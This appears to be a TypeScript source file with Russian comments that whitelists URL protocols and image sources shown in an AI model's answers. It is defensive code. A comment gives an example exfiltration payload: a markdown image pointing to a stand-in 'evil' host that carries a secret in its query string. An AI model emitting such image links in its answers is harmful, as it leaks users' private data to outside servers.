const SAFE_PROTOCOLS = new Set(['http:', 'https:', 'mailto:']);

/** Ссылки из ответов модели и веб-источников недоверенные: пускаем только http(s) и mailto. */
export function isSafeExternalUrl(url: string): boolean {
  if (typeof url !== 'string') return false;
  try {
    return SAFE_PROTOCOLS.has(new URL(url.trim()).protocol);
  } catch {
    return false;
  }
}

const STATIC_IMAGE_HANDLERS = ['data:image/', 'blob:'];

/**
 * Префиксы адресов картинок, которые можно показывать в ответе модели. Картинка грузится без клика,
 * поэтому чужой сайт (`![](https://evil/?d=секрет)`) увёл бы данные: разрешаем только файлы своего сервера.
 */
export function imageHandlers(serverUrl: string): string[] {
  try {
    return [...STATIC_IMAGE_HANDLERS, `${new URL(serverUrl).origin}/files/`];
  } catch {
    return [...STATIC_IMAGE_HANDLERS];
  }
}

export function isAllowedImageUrl(src: string, serverUrl: string): boolean {
  const value = src.trim().toLowerCase();
  return imageHandlers(serverUrl).some((prefix) => value.startsWith(prefix.toLowerCase()));
}
